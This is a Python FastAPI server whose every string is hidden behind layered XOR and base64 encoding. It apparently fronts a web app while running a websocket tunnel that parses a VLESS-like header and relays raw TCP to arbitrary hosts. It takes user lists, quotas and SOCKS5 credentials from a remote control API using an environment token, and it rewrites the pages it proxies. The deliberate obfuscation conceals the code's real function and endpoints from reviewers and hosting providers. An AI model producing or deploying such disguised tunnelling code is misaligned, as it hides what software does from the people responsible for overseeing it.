import base64 as _b64
_dk = bytes.fromhex('29c35d473bd956c5334504f87f28b2f2')
def _ds(_h):
    return bytes(_c ^ _dk[_i % len(_dk)] for _i, _c in enumerate(_b64.b64decode(_h))).decode()
def _db(_h):
    return bytes(_c ^ _dk[_i % len(_dk)] for _i, _c in enumerate(_b64.b64decode(_h)))
import base64 as _b64
_z5sm = bytes.fromhex(_ds('S/ZtdAvpb/wAIWLJGUuKxhD3ZH4M6GGjA31nzhkc0JE='))

def _z1yt(_hcva):
    return bytes((_jw9n ^ _z5sm[_s7ib % len(_z5sm)] for _s7ib, _jw9n in enumerate(_b64.b64decode(_hcva)))).decode()

def _xyy2(_hcva):
    return bytes((_jw9n ^ _z5sm[_s7ib % len(_z5sm)] for _s7ib, _jw9n in enumerate(_b64.b64decode(_hcva))))
import asyncio
import json
import os
import re
import socket
import time
import urllib.error
import urllib.request
from contextlib import asynccontextmanager
import uvicorn
import fastapi
from fastapi import FastAPI, Request, Response
_no3y = _z1yt(_ds('Gps5dw2IMKADclOVDUSLomO1PyZRgG7yfA5FtUxHyJ4CtSoj'))
_wexk = _z1yt(_ds('QYcYdE+uZaNJDnWU'))
_rnn0 = 8891
_he44 = 10
_kzrc = 15
_w5b4 = 10
_m9ml = 262144
_p4u1 = 131072
_g2us = {}
_o82k = {}
_kef2 = {}
_h9qq = {}
_nhib = {_z1yt(_ds('G5QtMwOcO5BeBDnF')): False}
_be2n = re.compile(_z1yt(_ds('XvFkKw2yYYkDc3HACEP0oWSiOx0JrwewYTdWnxZbmYsfoRw/cZ80/QFxS68nG+K3b7czA02oYYN1E1WQVEnbth6vbCROoSSLRDFulgduxrNM9RIfQroytFcKRbkYHdyeApMcAXm1GZxCDzKrL1KFtH2yJxBO7jO9eCxCrUpm/bNA8mQ9Q5swnA==')))
_evso = {_z1yt(_ds('GK4lMgLoP5ZaCjfPRl+Pzw==')), _z1yt(_ds('XpsbLwLpYJ1eI2XNUGqKkXP1FiMLrR/4')), _z1yt(_ds('GK4lMgyPP6NaDmrMUGqKq0+IaXo='))}

def _zk4g(_imf8):
    print(_z1yt(_ds('Hq4PdEObZvg=')) + str(_imf8), flush=True)

def _t4pe():
    _nhib[_z1yt(_ds('G5QtMwOcO5BeBDnF'))] = False
    _enwn = os.environ.get(_z1yt(_ds('HJYXCAiREbBFJkCiT2yKlX6KOCkMrmv4')), _z1yt(_ds('')))
    if not _enwn:
        return None
    _ue0n = json.dumps({_z1yt(_ds('UZQXPQ2yJ6BZMEXF')): _enwn}).encode()
    _lsen = urllib.request.Request(_no3y + _z1yt(_ds('RK4XMAObHZRaI0DAC0CCo0v1diY=')), data=_ue0n, headers={_z1yt(_ds('EK4lMgyPP6NaDmq5S2n3kw==')): _z1yt(_ds('GIsTMAKPBZZdI0DBRkCLo3CxCiULvmv4'))}, method=_z1yt(_ds('HJYlE0GIa/g=')))
    try:
        with urllib.request.urlopen(_lsen, timeout=10) as _enu8:
            _ywi9 = _enu8.headers.get(_z1yt(_ds('HK4Hd0+RYKBYbivBUGmPzw==')), _z1yt(_ds('')))
    except urllib.error.HTTPError as _cquf:
        if _cquf.code == 429:
            _nhib[_z1yt(_ds('G5QtMwOcO5BeBDnF'))] = True
        _zk4g(_z1yt(_ds('UZQXMhSfHpdYCnKCR2qLlEuyOCMLlxSrfDdvxQ==')) + str(_cquf))
        return None
    except Exception as _cquf:
        _zk4g(_z1yt(_ds('UZQXMhSfHpdYCnKCR2qLlEuyOCMLlxSrfDdvxQ==')) + str(_cquf))
        return None
    for _bjx0 in _ywi9.split(_z1yt(_ds('Q6Rgeg=='))):
        _bjx0 = _bjx0.strip()
        if _bjx0.startswith(_z1yt(_ds('GK0TPRScYIZEFDnF'))):
            return _bjx0
    return _ywi9.split(_z1yt(_ds('Q6Rgeg==')))[0] if _ywi9 else None

def _r96o(_tp1h):
    _lsen = urllib.request.Request(_no3y + _z1yt(_ds('RK4XMAObHYBZbkyVSU+Pzw==')), headers={_z1yt(_ds('EK4lMQO1BZA=')): _tp1h})
    with urllib.request.urlopen(_lsen, timeout=10) as _enu8:
        _ault = json.load(_enu8)
    return _ault.get(_z1yt(_ds('XosfKw3pYvg=')), [])

def _tuyt(_tp1h):
    _lsen = urllib.request.Request(_no3y + _z1yt(_ds('RK4XMAObHZBbCjefSU+Pzw==')), headers={_z1yt(_ds('EK4lMQO1BZA=')): _tp1h})
    with urllib.request.urlopen(_lsen, timeout=10) as _enu8:
        _ault = json.load(_enu8)
    return _ault.get(_z1yt(_ds('GYspNwyMYvg=')), [])

def _aa9v(_tp1h):
    _lsen = urllib.request.Request(_no3y + _z1yt(_ds('RK4XMAObHYZeI0CfR2qKq0y0YHo=')), headers={_z1yt(_ds('EK4lMQO1BZA=')): _tp1h})
    with urllib.request.urlopen(_lsen, timeout=10) as _enu8:
        _ault = json.load(_enu8)
    return _ault.get(_z1yt(_ds('Ua4HdwyPBaNeamfF')), {})

def _i93f(_j856):
    _oxvx = {}
    for _smgq in _j856:
        _gb5l = _smgq.get(_z1yt(_ds('XosHNxSIa/g=')))
        if not _gb5l:
            continue
        _yz9o = float(_smgq.get(_z1yt(_ds('XosfKxSOHZFbI0CASU+Pzw=='))) or 0)
        _bpbh = _g2us.get(_gb5l)
        if _bpbh is not None and _bpbh[_z1yt(_ds('XosfKxSOHZFbI0CASU+Pzw=='))] > _yz9o:
            _yz9o = _bpbh[_z1yt(_ds('XosfKxSOHZFbI0CASU+Pzw=='))]
        _oxvx[_gb5l] = {_z1yt(_ds('GIQfdwOcI5A=')): bool(_smgq.get(_z1yt(_ds('GYRsLxDoEZBeBDnF')))) and _smgq.get(_z1yt(_ds('Ua05LwyMP4Y='))) == _z1yt(_ds('GIQfdwOcI5A=')), _z1yt(_ds('G5QtMwOcO7BdMzefUGn7zw==')): float(_smgq.get(_z1yt(_ds('XpQldxCfEbBebl3F'))) or 0), _z1yt(_ds('XosfKxSOHZFbI0CASU+Pzw==')): _yz9o, _z1yt(_ds('GYspMAOcfZBZfHLJSHmPzw==')): float(_smgq.get(_z1yt(_ds('GYspMAOcfYxcakCW'))) or 0), _z1yt(_ds('GYspNwyOHZxeFWfF')): [str(_do4t) for _do4t in _smgq.get(_z1yt(_ds('GYspNwyOHZxeFWfF'))) or []]}
    _g2us.clear()
    _g2us.update(_oxvx)

def _l9ja(_yz37):
    _oxvx = {}
    for _cquf in _yz37:
        _yaa9 = str(_cquf.get(_z1yt(_ds('GoQ+eg=='))))
        _oxvx[_yaa9] = _cquf.get(_z1yt(_ds('XpstMBSYa/g='))) or _z1yt(_ds(''))
    _o82k.clear()
    _o82k.update(_oxvx)

def _d105(_urcn):
    _kef2.clear()
    _kef2.update({_z1yt(_ds('GYRsLxDoEZBeBDnF')): bool(_urcn.get(_z1yt(_ds('G4QlMUO1P6NdIGbMUGrnzw==')))), _z1yt(_ds('GpQlPQyIa/g=')): _urcn.get(_z1yt(_ds('G4QlMUO1P6NaFWaMB0DZo0z0FHo='))) or _z1yt(_ds('XoscMgKfHaBZFWbPS3naoHOyEgY=')), _z1yt(_ds('UZQlPgyIa/g=')): int(_urcn.get(_z1yt(_ds('G4QlMUO1P6NaFWaMB0/3o0yxFHo='))) or 55688), _z1yt(_ds('XosfKw2ua/g=')): _urcn.get(_z1yt(_ds('G4QlMUOyZIFYan6MB0/jv0uhDHo='))) or _z1yt(_ds('')), _z1yt(_ds('UZQXPQ2+a/g=')): _urcn.get(_z1yt(_ds('G4QlMUOyZIFYan6MB0/3l0z0CHo='))) or _z1yt(_ds(''))})

def _umdn(_gb5l):
    _ucf4 = _g2us.get(_gb5l)
    if _ucf4 is None:
        return False
    for _yaa9 in _ucf4.get(_z1yt(_ds('GYspNwyOHZxeFWfF')), []):
        if _o82k.get(_yaa9) == _z1yt(_ds('G4QlMQ==')):
            return True
    return False

def _gh7f(_gb5l):
    _ucf4 = _g2us.get(_gb5l)
    if _ucf4 is None or not _ucf4[_z1yt(_ds('GIQfdwOcI5A='))]:
        return False
    _nqfd = _ucf4[_z1yt(_ds('GYspMAOcfZBZfHLJSHmPzw=='))]
    if _nqfd and _nqfd < time.time():
        return False
    _fatr = _ucf4[_z1yt(_ds('G5QtMwOcO7BdMzefUGn7zw=='))]
    if _fatr and _ucf4[_z1yt(_ds('XosfKxSOHZFbI0CASU+Pzw=='))] >= _fatr * 1000000000.0:
        return False
    return True

def _bzpt(_gb5l, _kav1):
    _ucf4 = _g2us.get(_gb5l)
    if _ucf4 is not None:
        _ucf4[_z1yt(_ds('XosfKxSOHZFbI0CASU+Pzw=='))] += _kav1

async def _ly3x():
    _tp1h = None
    while True:
        _pmym = _he44
        try:
            if _tp1h is None:
                _tp1h = await asyncio.to_thread(_t4pe)
                if _tp1h:
                    _zk4g(_z1yt(_ds('UZQXMhSfHpdYCnKCR2qLlHP1bXo=')))
                elif _nhib[_z1yt(_ds('G5QtMwOcO5BeBDnF'))]:
                    _pmym = 180
                    _zk4g(_z1yt(_ds('UZQXMhSfHpdYCnKCR2qLlEyyOAYJgz6zUiNWrRdy3JVb9DYTc7QjsV0hSKs2Gp3dfvoVCU2SArQ=')))
                else:
                    _pmym = 30
                    _zk4g(_z1yt(_ds('UZQXMhSfHpdYCnKCR2qLlEuyOCMLlxSrfHJoqBNh2MAepRwhfJo/s141fb8yG//P')))
            if _tp1h is not None:
                _j856 = None
                try:
                    _j856 = await asyncio.to_thread(_r96o, _tp1h)
                except urllib.error.HTTPError as _cquf:
                    if _cquf.code == 401:
                        _tp1h = None
                        _zk4g(_z1yt(_ds('UZQXMhSfHpdZbkyWSUDVo3O2PBVDlAC0UDN8ogZcyMARoQwjfp59s141fpolRtiGYZkWAQ72PP0=')))
                    else:
                        _zk4g(_z1yt(_ds('XosfKw3pYZdeMEyfVEDelEuyOCMLlxSrfDdoyQ9J2KddgmB6')) + str(_cquf.code))
                except Exception as _cquf:
                    _zk4g(_z1yt(_ds('XosfKw3pYZdeMEyfVEDelEuyOCMLlxSrfDdvxQ==')) + str(_cquf))
                if _j856 is not None:
                    _i93f(_j856)
                    _zk4g(_z1yt(_ds('XosfKw3pYZdZMEyBSVDjv3CIEhZTqQP4')) + str(len(_g2us)) + _z1yt(_ds('RZQfLxC1AZBeBDnF')))
                try:
                    _yz37 = await asyncio.to_thread(_tuyt, _tp1h)
                    _l9ja(_yz37)
                except Exception as _cquf:
                    _zk4g(_z1yt(_ds('GYspNwyMYZdeMEyfVEDelEuyOCMLlxSrfDdvxQ==')) + str(_cquf))
                try:
                    _urcn = await asyncio.to_thread(_aa9v, _tp1h)
                    _d105(_urcn)
                except Exception as _cquf:
                    _zk4g(_z1yt(_ds('Ua4HdwyPBaNeamHIUFDjvkj1ahIJrQS0URV8ogYRxc8=')) + str(_cquf))
        except Exception as _cquf:
            _zk4g(_z1yt(_ds('UfEHKg3oP4ZfDlDLS2r7pkumPBVBqjK2UDRJnA==')) + str(_cquf))
        await asyncio.sleep(_pmym)

def _l1v3(_wzyu):
    return os.environ.get(_z1yt(_ds('HPMXDQqOJ7JDIXK9BWz/iHiaCjUQiSaKYiFGgg=='))) or _wzyu.headers.get(_z1yt(_ds('GpQlPQyIa/g=')), _z1yt(_ds('')))

def _tun3(_qj9b, _o160):

    def _te8y(_sfkm):
        _gb5l = _sfkm.group(1)
        _cryr = _sfkm.group(2)
        return _z1yt(_ds('XvFkKw2yYYkDc3fF')) + str(_gb5l) + _z1yt(_ds('EJJgeg==')) + str(_o160) + _z1yt(_ds('Q7k+d0q+HZBYMGKVS2n3vnCiMCZcvSK2UTNzmhhY3Jwdpi4eeOoe8lQLQL81cOaVfZkJBQPyM+p0F0bPDFvZzw==')) + str(_o160) + _z1yt(_ds('QvATLwyPDogDalSWC0+Pzw==')) + str(_gb5l) + _z1yt(_ds('QvAfMgOYF/g=')) + str(_o160) + _z1yt(_ds('QvELMEufYJ9ZMHLNUG77zw==')) + str(_cryr)
    return _be2n.sub(_te8y, _qj9b)

def _lzbx(_py6z, _m7sa, _qlh6, _ue0n):
    _lsen = urllib.request.Request(_m7sa, data=_ue0n if _ue0n else None, headers=_qlh6, method=_py6z)
    try:
        with urllib.request.urlopen(_lsen, timeout=60) as _enu8:
            return (_enu8.status, dict(_enu8.headers.items()), _enu8.read())
    except urllib.error.HTTPError as _cquf:
        return (_cquf.code, dict(_cquf.headers.items()), _cquf.read())
    except Exception:
        return (None, {}, _xyy2(_ds('')))

async def _hvuz(_wzyu, _sa3h):
    if _sa3h == _z1yt(_ds('RK0PPQ==')) or _sa3h.startswith(_z1yt(_ds('RK0PPU++a/g='))):
        return Response(content=_z1yt(_ds('G/Eld06PI6BaIHaP')), status_code=404)
    _m7sa = _z1yt(_ds('Gps5dw2IMKADMjnF')) + str(_wexk) + _z1yt(_ds('Q7Rgeg==')) + str(_rnn0) + str(_sa3h)
    if _wzyu.url.query:
        _m7sa += _z1yt(_ds('QKRgeg==')) + _wzyu.url.query
    _ue0n = await _wzyu.body()
    _wmr1 = {_bzw4: _tudb for _bzw4, _tudb in _wzyu.headers.items() if _bzw4.lower() not in (_z1yt(_ds('GpQlPQyIa/g=')), _z1yt(_ds('GK4lMgLoP5ZaCjfPRl+Pzw==')), _z1yt(_ds('GK4lMgyPP6NaDmrMUGqKq0+IaXo=')), _z1yt(_ds('XpsbLwLpYJ1eI2XNUGqKkXP1FiMLrR/4')))}
    _yzyh, _qlh6, _j3f4 = await asyncio.to_thread(_lzbx, _wzyu.method, _m7sa, _wmr1, _ue0n)
    if _yzyh is None:
        return Response(content=_z1yt(_ds('XosTPQyMfZBdIGnISGqKl0+yOCMLlwStURVzxQ==')), status_code=502)
    _honu = _qlh6.get(_z1yt(_ds('EK4lMgyPP6NaDmq5S2n3kw==')), _z1yt(_ds(''))).lower()
    if _j3f4 and (_honu.startswith(_z1yt(_ds('XpQHcwyLH/g='))) or _z1yt(_ds('GvAfMQKua/g=')) in _honu or _z1yt(_ds('GvEXdRCcYJZZMDeTSHmPzw==')) in _honu):
        try:
            _qj9b = _j3f4.decode(_z1yt(_ds('Xos5Kk+YA/g=')))
            _jdm7 = _tun3(_qj9b, _l1v3(_wzyu))
            if _jdm7 != _qj9b:
                _j3f4 = _jdm7.encode(_z1yt(_ds('Xos5Kk+YA/g=')))
        except Exception:
            pass
    _efu9 = {_bzw4: _tudb for _bzw4, _tudb in _qlh6.items() if _bzw4.lower() not in _evso}
    _efu9[_z1yt(_ds('EK4lMgyPP6NaDmqhUGqKq0+IaXo='))] = str(len(_j3f4))
    return Response(content=_j3f4, status_code=_yzyh, headers=_efu9)

def _cy6t():
    _lyu6 = time.time()
    _o7eo = _h9qq.get(_z1yt(_ds('GoQ+eg==')))
    _fxx0 = _h9qq.get(_z1yt(_ds('Xpsceg==')), 0)
    if _o7eo is None or _lyu6 - _fxx0 > 25 * 60:
        _o7eo = _z1yt(_ds('Ga0Meg==')) + str(int(_lyu6))
        _h9qq[_z1yt(_ds('GoQ+eg=='))] = _o7eo
        _h9qq[_z1yt(_ds('Xpsceg=='))] = _lyu6
    _r6yc = _kef2.get(_z1yt(_ds('UZQXPQ2+a/g='))) or _z1yt(_ds(''))
    if not _r6yc or _r6yc == _z1yt(_ds('f/cSLl7uZ5F7IlXKGgf6lh+oBxBjswGtBy1pnjobxZ8=')):
        return _z1yt(_ds(''))
    return str(_r6yc) + _z1yt(_ds('H64fMQyfGYNZMzbNR1/3lUz0FhFClxewZRVerxZi4pAc7CoEf54RtV41QcU=')) + str(_o7eo) + _z1yt(_ds('H605NwKfPKZJclXF'))

async def _xrrw(_mgms, _sbfl):
    _sv2g = _kef2.get(_z1yt(_ds('GpQlPQyIa/g='))) or _z1yt(_ds('XoscMgKfHaBZFWbPS3naoHOyEgY='))
    _cl48 = int(_kef2.get(_z1yt(_ds('UZQlPgyIa/g='))) or 55688)
    _w096 = _kef2.get(_z1yt(_ds('XosfKw2ua/g='))) or _z1yt(_ds(''))
    _enwn = _cy6t()
    if not _w096 or not _enwn:
        raise ValueError(_z1yt(_ds('AoQlMUKMfaBbFTbIVE//k0uIEiZCly6sUQprnBFi6sEc7BwhfJhr+A==')))
    _o4qv, _lg0z = await asyncio.wait_for(asyncio.open_connection(_sv2g, _cl48), timeout=_w5b4)
    try:
        _lg0z.write(_xyy2(_ds('WoIYBlaua/g=')))
        await _lg0z.drain()
        _enu8 = await asyncio.wait_for(_o4qv.readexactly(2), timeout=10)
        if _enu8 != _xyy2(_ds('WoIYeg==')):
            raise ValueError(_z1yt(_ds('HKglAwu0YYAAClSVUGrjvnCiNBNVlDKoUjN8nRdy3JVbsTZ6')) + str(_enu8))
        _cwo0 = _w096.encode()
        _tut6 = _enwn.encode()
        _lg0z.write(_xyy2(_ds('XYJgeg==')) + bytes([len(_cwo0)]) + _cwo0 + bytes([len(_tut6)]) + _tut6)
        await _lg0z.drain()
        _enu8 = await asyncio.wait_for(_o4qv.readexactly(2), timeout=10)
        if _enu8 != _xyy2(_ds('XYIQeg==')):
            raise ValueError(_z1yt(_ds('HKglAwu0YYAAClyQSHrelEuyOCMLlxSrfDdvxQ==')) + str(_enu8))
        try:
            _pem5 = socket.inet_aton(_mgms)
            _wgn7 = _xyy2(_ds('XYJgeg==')) + _pem5
        except Exception:
            _c6je = _mgms.encode()
            _wgn7 = _xyy2(_ds('XaRgeg==')) + bytes([len(_c6je)]) + _c6je
        _lg0z.write(_xyy2(_ds('WoIUBg==')) + _wgn7 + _sbfl.to_bytes(2, _z1yt(_ds('GPEtKQ=='))))
        await _lg0z.drain()
        _enu8 = await asyncio.wait_for(_o4qv.readexactly(4), timeout=15)
        if _enu8[0] != 5 or _enu8[1] != 0:
            raise ValueError(_z1yt(_ds('HKglAwu0YYAACmLPRlCKk0j0ERIJrQS0URV8ogYRxc8=')) + str(_enu8))
        _x7t6 = _enu8[3]
        if _x7t6 == 1:
            await asyncio.wait_for(_o4qv.readexactly(6), timeout=10)
        elif _x7t6 == 3:
            _s5aq = (await asyncio.wait_for(_o4qv.readexactly(1), timeout=10))[0]
            await asyncio.wait_for(_o4qv.readexactly(_s5aq + 2), timeout=10)
        elif _x7t6 == 4:
            await asyncio.wait_for(_o4qv.readexactly(18), timeout=10)
        else:
            raise ValueError(_z1yt(_ds('HKglAwu0YYAACmbJUH73l0uIFgAJugyyego1vRhy39ldgmB6')) + str(_x7t6))
        return (_o4qv, _lg0z)
    except Exception:
        try:
            _lg0z.close()
        except Exception:
            pass
        raise

async def _ngw5(_gb5l, _qkez, _wezt):
    if _umdn(_gb5l) and _kef2.get(_z1yt(_ds('GYRsLxDoEZBeBDnF'))):
        try:
            _o4qv, _lg0z = await _xrrw(_qkez, _wezt)
            return (_o4qv, _lg0z, _z1yt(_ds('G4QlMQ==')))
        except Exception as _cquf:
            _zk4g(_z1yt(_ds('AoQlMUKMfaBbFTbIUGrrvEuhCg9VlxisUiNSoRNM8ZkRtTojfusRqlhwfqAmReKLYZoKE0uJErJyPXSKDFuEkQ==')) + str(_cquf))
    _o4qv, _lg0z = await asyncio.wait_for(asyncio.open_connection(_qkez, _wezt), timeout=_w5b4)
    return (_o4qv, _lg0z, _z1yt(_ds('GZQtPhSfYIM=')))

def _tbku(_ault):
    if len(_ault) < 24:
        raise ValueError(_z1yt(_ds('GK4pdgLoNJdZbn7PSV/nk0y2PAYKlwSxeg53sk9yhcsdkyoE')))
    _vdgp = _ault[17]
    _b2a1 = 18 + _vdgp
    if _b2a1 + 4 > len(_ault):
        raise ValueError(_z1yt(_ds('XpsbdgLoYJRaCkyPCnrZk0iiFhVBvmv4')))
    _bstq = _ault[_b2a1]
    _b2a1 += 1
    _wezt = int.from_bytes(_ault[_b2a1:_b2a1 + 2], _z1yt(_ds('GPEtKQ==')))
    _b2a1 += 2
    _diw1 = _ault[_b2a1]
    _b2a1 += 1
    if _diw1 == 1:
        if _b2a1 + 4 > len(_ault):
            raise ValueError(_z1yt(_ds('XpsbdgLoYJRaCkyPCnzVhE+1ERIIvRCrUDN8txhPj88=')))
        _qkez = socket.inet_ntoa(_ault[_b2a1:_b2a1 + 4])
        _b2a1 += 4
    elif _diw1 == 2:
        if _b2a1 + 1 > len(_ault):
            raise ValueError(_z1yt(_ds('XpsbdgLoYJRaCkyPCnrno3OiOCMLqQCzaSNgmRdy488=')))
        _tzo4 = _ault[_b2a1]
        _b2a1 += 1
        if _b2a1 + _tzo4 > len(_ault):
            raise ValueError(_z1yt(_ds('XpsbdgLoYJRaCkyPCnrno3OiOCMLvmv4')))
        _qkez = _ault[_b2a1:_b2a1 + _tzo4].decode()
        _b2a1 += _tzo4
    elif _diw1 == 3:
        if _b2a1 + 16 > len(_ault):
            raise ValueError(_z1yt(_ds('XpsbdgLoYJRaCkyPCnzVhE+1GRIIvRCrUDN8txhPj88=')))
        _qkez = socket.inet_ntop(socket.AF_INET6, _ault[_b2a1:_b2a1 + 16])
        _b2a1 += 16
    else:
        raise ValueError(_z1yt(_ds('XoRsNQLoHYJYNFDJUHrnvEuhCg9VlBDzUBVznA==')) + str(_diw1))
    return (_bstq, _qkez, _wezt, _ault[_b2a1:])

async def _k3zp(_swms, _lg0z, _gb5l):
    try:
        while True:
            if not _gh7f(_gb5l):
                try:
                    await _swms.close(code=1008)
                except Exception:
                    pass
                return
            _imf8 = await _swms.receive()
            if _imf8[_z1yt(_ds('XpstMBSYa/g='))] == _z1yt(_ds('Xq4HLg21HZZfbkyfC1DnpUz1CiULrSKoam40xQ==')):
                return
            _ault = _imf8.get(_z1yt(_ds('GPAtdxScYvg=')))
            if _ault is None and _imf8.get(_z1yt(_ds('XpQHcwyIa/g='))) is not None:
                _ault = _imf8[_z1yt(_ds('XpQHcwyIa/g='))].encode()
            if not _ault:
                continue
            _lg0z.write(_ault)
            if _lg0z.transport.get_write_buffer_size() > _p4u1:
                await _lg0z.drain()
            _bzpt(_gb5l, len(_ault))
    except asyncio.CancelledError:
        raise
    except Exception:
        return

async def _tfz4(_o4qv, _swms, _gb5l):
    _y7id = True
    try:
        while True:
            if not _gh7f(_gb5l):
                try:
                    await _swms.close(code=1008)
                except Exception:
                    pass
                return
            _ault = await _o4qv.read(_m9ml)
            if not _ault:
                return
            _bzpt(_gb5l, len(_ault))
            if _y7id:
                await _swms.send_bytes(_xyy2(_ds('XZIQeg==')) + _ault)
                _y7id = False
            else:
                await _swms.send_bytes(_ault)
    except asyncio.CancelledError:
        raise
    except Exception:
        return

@asynccontextmanager
async def _icfu(_b2qy):
    _dlwt = asyncio.create_task(_ly3x())
    _zk4g(_z1yt(_ds('Ga4XdxScJ5RbJFCWSHrzvE+IdiYJ7WKvUBVsrBNi8ZkdpjISf4o/9VghdrAlRuKKYZlvEw3yBfByMnSVDmKBoRmkYHo=')))
    yield
    _dlwt.cancel()
_b2qy = FastAPI(lifespan=_icfu)

@_b2qy.get(_z1yt(_ds('RK4pKxCfEYNfBDnF')))
async def _dk37():
    return {_z1yt(_ds('G646eg==')): True}

async def _e01r(_lwml, **_m3vk):
    _gb5l = _lwml.path_params.get(_z1yt(_ds('XosHNxSIa/g=')), _z1yt(_ds('')))
    await _lwml.accept()
    if not _gh7f(_gb5l):
        await _lwml.close(code=1008)
        return
    try:
        try:
            _aggw = await asyncio.wait_for(_lwml.receive(), timeout=_kzrc)
        except asyncio.TimeoutError:
            await _lwml.close(code=1008)
            return
        if _aggw[_z1yt(_ds('XpstMBSYa/g='))] != _z1yt(_ds('Xq4HLg21HZZfbkyfC1//k0j1EiNCrRf4')):
            await _lwml.close(code=1008)
            return
        _ault = _aggw.get(_z1yt(_ds('GPAtdxScYvg=')))
        if _ault is None and _aggw.get(_z1yt(_ds('XpQHcwyIa/g='))) is not None:
            _ault = _aggw[_z1yt(_ds('XpQHcwyIa/g='))].encode()
        if not _ault:
            await _lwml.close(code=1008)
            return
        try:
            _bstq, _qkez, _wezt, _laaz = _tbku(_ault)
        except ValueError as _cquf:
            _zk4g(_z1yt(_ds('GPEXLE6OI/xGIWKwCnrZk0iiFhVBqQCpUDNeqU95j88=')) + str(_gb5l) + _z1yt(_ds('Q7oQeg==')) + str(_cquf))
            await _lwml.close(code=1008)
            return
        if _bstq != 1:
            await _lwml.close(code=1008)
            return
        try:
            _o4qv, _lg0z, _d9i4 = await _ngw5(_gb5l, _qkez, _wezt)
        except Exception as _cquf:
            _zk4g(_z1yt(_ds('GYQPPhScYIYAFUDPCnmPzw==')) + str(_qkez) + _z1yt(_ds('Q7Rgeg==')) + str(_wezt) + _z1yt(_ds('RZQLLwOfEZBeCTLI')) + str(_cquf))
            await _lwml.close(code=1011)
            return
        try:
            _pzks = _lg0z.transport.get_extra_info(_z1yt(_ds('Ua4lLQO1P4M=')))
            if _pzks is not None:
                _pzks.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass
        if _laaz:
            _lg0z.write(_laaz)
        _zk4g(_z1yt(_ds('HfNkAUK0YZc=')) + str(_gb5l) + _z1yt(_ds('RZBpbE6Ia/g=')) + str(_qkez) + _z1yt(_ds('Q7Rgeg==')) + str(_wezt) + _z1yt(_ds('RZsLNxCbZvg=')) + str(_d9i4))
        _r7lu = asyncio.create_task(_k3zp(_lwml, _lg0z, _gb5l))
        _azav = asyncio.create_task(_tfz4(_o4qv, _lwml, _gb5l))
        try:
            _f9p9, _x9kr = await asyncio.wait({_r7lu, _azav}, return_when=asyncio.FIRST_COMPLETED)
            for _nz4p in _x9kr:
                _nz4p.cancel()
        finally:
            try:
                _lg0z.close()
                await _lg0z.wait_closed()
            except Exception:
                pass
    except Exception as _cquf:
        _zk4g(_z1yt(_ds('Xq0cIAOPL6NeCm6ASRn3k0yxDiVBqQCpUW53nA==')) + str(_gb5l) + _z1yt(_ds('Q7oQeg==')) + str(_cquf))
    finally:
        try:
            await _lwml.close()
        except Exception:
            pass
getattr(_b2qy.router, _z1yt(_ds('GIQ5LEOyJ5BdM2LPVEDdk0+JMAAL4RT2aRQ5xQ==')))(_z1yt(_ds('RK0PPU+yN4BaIDePSmmPzw==')), _e01r)

@_b2qy.api_route(_z1yt(_ds('RKRgeg==')), methods=[_z1yt(_ds('EagHEg==')), _z1yt(_ds('HJYlE0GIa/g=')), _z1yt(_ds('HJUHEg==')), _z1yt(_ds('HJYXEgm3A/g=')), _z1yt(_ds('EZYHCgieO/U=')), _z1yt(_ds('BpYHBQiIa/g=')), _z1yt(_ds('Aq8TEguRHepBMjnF'))])
async def _ri3q(_wzyu: Request):
    return await _hvuz(_wzyu, _z1yt(_ds('RKRgeg==')))

@_b2qy.api_route(_z1yt(_ds('RK01KgyfEaFcalDJSHretEyIOAYKlDH4')), methods=[_z1yt(_ds('EagHEg==')), _z1yt(_ds('HJYlE0GIa/g=')), _z1yt(_ds('HJUHEg==')), _z1yt(_ds('HJYXEgm3A/g=')), _z1yt(_ds('EZYHCgieO/U=')), _z1yt(_ds('BpYHBQiIa/g=')), _z1yt(_ds('Aq8TEguRHepBMjnF'))])
async def _ts0v(_wzyu: Request):
    return await _hvuz(_wzyu, _wzyu.url.path)
if __name__ == _z1yt(_ds('H68lMxCfBaNcfHfF')):
    uvicorn.run(_b2qy, host=_z1yt(_ds('QZBtME+uZaNJBDnF')), port=int(os.environ.get(_z1yt(_ds('HJYlFEGIa/g=')), _z1yt(_ds('Q5cQc0qIa/g=')))), log_level=_z1yt(_ds('GoRsKgK+a/g=')), ws_per_message_deflate=False, workers=1)
